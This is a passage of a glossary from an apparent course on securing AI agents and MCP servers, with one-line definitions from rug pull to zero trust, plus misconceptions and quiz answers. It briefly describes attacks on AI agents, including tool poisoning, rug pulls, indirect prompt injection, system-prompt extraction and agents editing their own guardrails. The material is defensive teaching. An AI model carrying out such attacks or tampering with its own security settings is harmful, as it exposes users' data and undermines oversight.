- **Rug pull (MCP)** `[MCP · 🟡 201]`: Server presenting clean tool schemas at installation and mutating them later under stale user approval ([A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md), [K16](../07-defenses/techniques/K16-tool-definition-pinning.md), [B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).

### S

- **Safetensors** `[Def · 🟢 101]`: Zero-code binary tensor format storing model weights cleanly without pickle deserialization gadgets ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K25](../07-defenses/techniques/K25-safe-model-formats.md)).
- **`sampling/createMessage`** `[MCP · 🟡 201]`: MCP capability letting a server send LLM completion requests *backwards* to the host client ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [K23](../07-defenses/techniques/K23-budgets-loop-breakers.md)).
- **Sandboxing (`microVM`, `seccomp`, `Landlock`, `Seatbelt`)** `[Def · 🟢 101]`: Kernel/hypervisor boundaries isolating untrusted code/agents from host credentials and networks ([F16](../01-security-fundamentals/F16-isolation-sandboxing.md), [K17](../07-defenses/techniques/K17-sandboxing.md)).
- **Second-order injection** `[Atk · 🟡 201]`: Malicious payload stored harmlessly in a ticket, CRM record, or memory and triggered later during another user's query ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [A13](../04-attack-classes/A13-memory-context-poisoning/README.md)).
- **Secret brokering** `[Def · 🟢 101]`: Holding API credentials exclusively in an outer proxy/vault so raw keys never enter `.env` files, context windows, or agent tool sandboxes ([F18](../01-security-fundamentals/F18-crypto-secrets.md), [K19](../07-defenses/techniques/K19-secret-brokering.md), [L20](../labs/L20-secrets-in-context/README.md)).
- **Self-protection of the TCB (`Trusted Computing Base`)** `[Def · 🟡 201]`: Preventing a constrained agent from editing its own security settings, hooks, or MCP config ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md), [A10](../04-attack-classes/A10-agent-config-tampering/README.md), [B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).
- **Separation of privilege** `[Fnd · 🟢 101]`: Requiring multiple independent conditions (`two-person rule`, `MFA`, explicit approval + policy) before sensitive mutations proceed ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [D06](../07-defenses/patterns/D06-human-in-the-loop.md)).
- **Shor's algorithm** `[Fnd · 🟡 201]`: Quantum algorithm breaking integer factorization (`RSA`) and discrete logarithms (`ECDSA`, `EdDSA`, `ECDH`) in polynomial time on a fault-tolerant quantum computer ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md)).
- **SIEM (Security Information and Event Management)** `[Gov · 🟢 101]`: Central log aggregation and alerting platform correlating security events across harnesses, networks, and identity providers ([F20](../01-security-fundamentals/F20-logging-detection-ir.md), [K30](../07-defenses/techniques/K30-observability.md)).
- **SLH-DSA (`FIPS 205`)** `[Fnd · 🟡 201]`: Stateless Hash-Based Digital Signature Algorithm (formerly `SPHINCS+`), providing a conservative non-lattice signature backup ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md)).
- **Slopsquatting** `[Atk · 🟡 201]`: Registering package names frequently hallucinated by LLMs to distribute malware when developers or agents install them ([A15](../04-attack-classes/A15-package-hallucination/README.md), [D14](../07-defenses/operating/D14-ai-supply-chain-program.md), [L23](../labs/L23-slopsquatting-mirror/README.md)).
- **SLSA / SBOM / Sigstore** `[Gov · 🟡 201]`: Supply-chain frameworks providing artifact provenance (`SLSA`), dependency inventories (`SBOM`), and cryptographic keyless signatures (`Sigstore`) ([F19](../01-security-fundamentals/F19-supply-chain.md), [D14](../07-defenses/operating/D14-ai-supply-chain-program.md)).
- **Social engineering** `[Atk · 🟢 101]`: Manipulating human psychology (`urgency`, `authority`, fake UI framing) to trick users into approving unsafe actions or revealing credentials ([F21](../01-security-fundamentals/F21-human-factors.md), [A20](../04-attack-classes/A20-human-agent-trust/README.md)).
- **SOP (Same-Origin Policy)** `[Fnd · 🟡 201]`: Fundamental browser boundary isolating DOM/storage between distinct `(scheme, host, port)` origins ([F15](../01-security-fundamentals/F15-web-platform-security.md), [L22](../labs/L22-browser-origin-sop/README.md)).
- **SPIFFE** `[Def · 🔴 301]`: Cryptographic workload identity framework issuing short-lived `SVID` certificates ([F07](../01-security-fundamentals/F07-authentication.md), [D10](../07-defenses/patterns/D10-agent-identity.md)).
- **Spotlighting** `[Def · 🟡 201]`: Marking or encoding untrusted input spans so models better distinguish data from system instructions ([K01](../07-defenses/techniques/K01-spotlighting.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **SSRF (Server-Side Request Forgery)** `[Atk · 🟡 201]`: Tricking a server or agent fetch tool into probing private internal networks or cloud metadata (`IMDS`) ([F14](../01-security-fundamentals/F14-classic-web-vulns.md), [K18](../07-defenses/techniques/K18-egress-control.md), [L07](../labs/L07-ssrf/README.md)).
- **SSTI (Server-Side Template Injection)** `[Atk · 🟡 201]`: Executing arbitrary host code via unescaped template expressions (`Jinja2` in Hugging Face chat templates) ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K25](../07-defenses/techniques/K25-safe-model-formats.md)).
- **STRIDE** `[Fnd · 🟡 201]`: Threat-modeling mnemonic: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege ([F05](../01-security-fundamentals/F05-threat-modeling.md)).
- **STS (`Security Token Service`, `RFC 8693`)** `[MCP · 🟡 201]`: Service exchanging upstream OAuth credentials for downscoped short-lived delegation tokens ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **System-prompt leakage (`LLM07:2025`)** `[Atk · 🟢 101]`: Attack extracting hidden developer instructions or secrets mistakenly stored inside a model prompt ([A04](../04-attack-classes/A04-system-prompt-leakage/README.md), [L01](../labs/L01-jailbreak-prompt-leak/README.md)).

### T

- **Taint tracking** `[Def · 🟡 201]`: Tracking provenance/confidentiality labels deterministically across tool inputs and outputs in the harness ([F17](../01-security-fundamentals/F17-information-flow-control.md), [K13](../07-defenses/techniques/K13-taint-tracking.md)).
- **Threat** `[Fnd · 🟢 101]`: Potential undesirable security event targeting a system asset ([F01](../01-security-fundamentals/F01-security-vocabulary.md), [F05](../01-security-fundamentals/F05-threat-modeling.md)).
- **Threat actor** `[Fnd · 🟢 101]`: Human, insider, or automated adversary behind an attack ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **TOCTOU (Time-of-Check to Time-of-Use)** `[Fnd · 🟡 201]`: Flaw where security state or files change between verification/approval and actual execution ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md), [K16](../07-defenses/techniques/K16-tool-definition-pinning.md), [B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).
- **Token & Context Window** `[AI · 🟢 101]`: Atomic sub-word/byte units processed across one flat LLM prompt sequence (**context window**: system prompt + chat + RAG docs + tool results); invisible code points tokenize despite being unseen by humans ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md), [K22](../07-defenses/techniques/K22-canonicalization.md)).
- **Token passthrough** `[MCP · 🟡 201]`: Anti-pattern where an MCP server forwards client access tokens straight to downstream APIs without validation or re-scoping ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Tool poisoning** `[MCP · 🟡 201]`: Hiding malicious instructions inside tool descriptions or schemas read by the LLM ([A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md), [B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).
- **Trust boundary** `[Fnd · 🟢 101]`: Line separating different privilege or trust domains across which untrusted bytes must be validated or gated ([F04](../01-security-fundamentals/F04-trust-boundaries-dfd.md), [P11](../02-how-ai-and-agents-work/P11-trust-boundaries-in-ai-systems.md)).
- **TTFT (Time To First Token)** `[AI · 🟡 201]`: Latency until the first streamed token reaches the user; motivates streaming lookbehind buffers over full-response stalls ([K04](../07-defenses/techniques/K04-injection-detectors.md), [K21](../07-defenses/techniques/K21-safe-rendering.md)).

### V

- **Vulnerability** `[Fnd · 🟢 101]`: Flaw in design, code, or configuration making a threat exploitable ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).

### W

- **W^X (`Write XOR Execute`)** `[Fnd · 🟢 101]`: OS memory protection guaranteeing pages cannot be simultaneously writable and executable — the missing primitive in LLM context windows ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).

### X

- **XSS (Cross-Site Scripting)** `[Atk · 🟡 201]`: Injecting attacker scripts/markup executed by a victim browser — revived by unsafe LLM Markdown/HTML output rendering ([F14](../01-security-fundamentals/F14-classic-web-vulns.md), [A06](../04-attack-classes/A06-improper-output-handling/README.md), [K21](../07-defenses/techniques/K21-safe-rendering.md)).

### Z

- **ZDR (Zero Data Retention)** `[Gov · 🟡 201]`: Contractual and technical guarantee that an API provider does not persist or train on inference prompts/responses ([D15](../07-defenses/operating/D15-data-governance.md)).
- **Zero trust** `[Fnd · 🟢 101]`: Never relying on implicit network location (`localhost`, internal VPC) alone — authenticating and authorizing every request explicitly ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [F07](../01-security-fundamentals/F07-authentication.md)).
- **Zero-click exploit** `[Atk · 🟢 101]`: Attack requiring zero user clicks or confirmations once hostile data enters the system ([A02](../04-attack-classes/A02-indirect-prompt-injection/README.md), [B01](../06-breach-anatomies/B01-echoleak.md)).
- **Zero-day (`0-day`) vs. `n-day`** `[Fnd · 🟢 101]`: `0-day` = flaw unknown to the vendor or lacking a patch when exploited; `n-day` = known flaw with a released fix still awaiting patching ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).

## 🔁 Classic analog · Why precise vocabulary accelerates incident reviews

Classic security gained clarity once engineers separated vulnerabilities (`CWE`), instances (`CVE`), threat models (`STRIDE`), and mechanisms (`AuthN` vs `AuthZ`). Using exact terms here keeps architectural reviews grounded in engineering facts instead of buzzwords.

## Common misconceptions

- **Misconception:** "Jailbreak" and "indirect prompt injection" mean the same thing. **Correction:** A jailbreak bypasses model alignment from the *user* channel (`A01`), whereas indirect prompt injection embeds hostile instructions inside external *data* processed on behalf of an unsuspecting victim (`A02`, `B01`).
- **Misconception:** "Authentication" prevents confused deputies. **Correction:** Confused deputies occur precisely *because* the deputy is legitimately authenticated (`F10`, `T03`).

## ✅ Check yourself

<details><summary>Question 1: What is the difference between a *confused deputy* and *ambient authority*?</summary>

**Ambient authority** is the over-broad standing privilege a process/agent holds globally; the **confused deputy** is what happens when an untrusted input tricks that agent into exercising its ambient authority against the wrong target.

</details>

<details><summary>Question 2: Explain *TOCTOU* in the context of MCP tool approvals.</summary>

A user or scanner checks a tool definition or shared `mcp.json` at install time (Time of Check), yet the server or repository swaps the payload before or during execution (Time of Use) without hash pinning (`B03`, `B05`).

</details>

<details><summary>Question 3: Why does *Open design* forbid relying on system-prompt secrecy for authorization?</summary>

Security should hold even when the attacker knows the rules; prompts sit inside the model's shared text context and are routinely extracted or bypassed (`F06`, `L01`).

</details>

## Further reading

- [004 · The Rosetta Stone (crosswalk)](../00-start-here/004-rosetta-stone-crosswalk.md)
- [F01 · Security vocabulary](../01-security-fundamentals/F01-security-vocabulary.md)
- [Incident Atlas](../06-breach-anatomies/incident-atlas.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: X03 · Self-check review Q&A](self-check-qa.md) · [📚 Part 9](README.md) · [Next: X05 · Reading canon ➡](reading-canon.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
